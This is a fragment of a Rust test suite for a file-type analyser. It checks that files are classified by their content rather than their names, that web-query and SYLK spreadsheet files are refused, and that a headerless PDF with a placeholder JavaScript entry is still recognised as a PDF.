        fs::write(&named, "just some text").unwrap();
        assert_eq!(analyze_file(&named, &folder).unwrap().0.file_type, "pdf");
        let marked = folder.join("marked.doc");
        fs::write(&marked, "junk before %PDF-1.4").unwrap();
        assert_eq!(analyze_file(&marked, &folder).unwrap().0.file_type, "pdf");
        // Neither is a file of a kind that is not read, whatever its name says
        for (name, text) in [
            ("query.iqy", "WEB\n1\nhttp://one.example.test/"),
            ("sheet.slk", "ID;P\nE\n"),
        ] {
            let unread = folder.join(name);
            fs::write(&unread, text).unwrap();
            assert!(analyze_file(&unread, &folder).is_err(), "{name}");
        }
        // A PDF without its header is told by the marks of its objects
        let headless = folder.join("headless.bin");
        fs::write(&headless, "1 0 obj\n<< /JS (x) >>\nendobj\n").unwrap();
        assert_eq!(analyze_file(&headless, &folder).unwrap().0.file_type, "pdf");
        let _ = fs::remove_dir_all(&folder);
    }
}
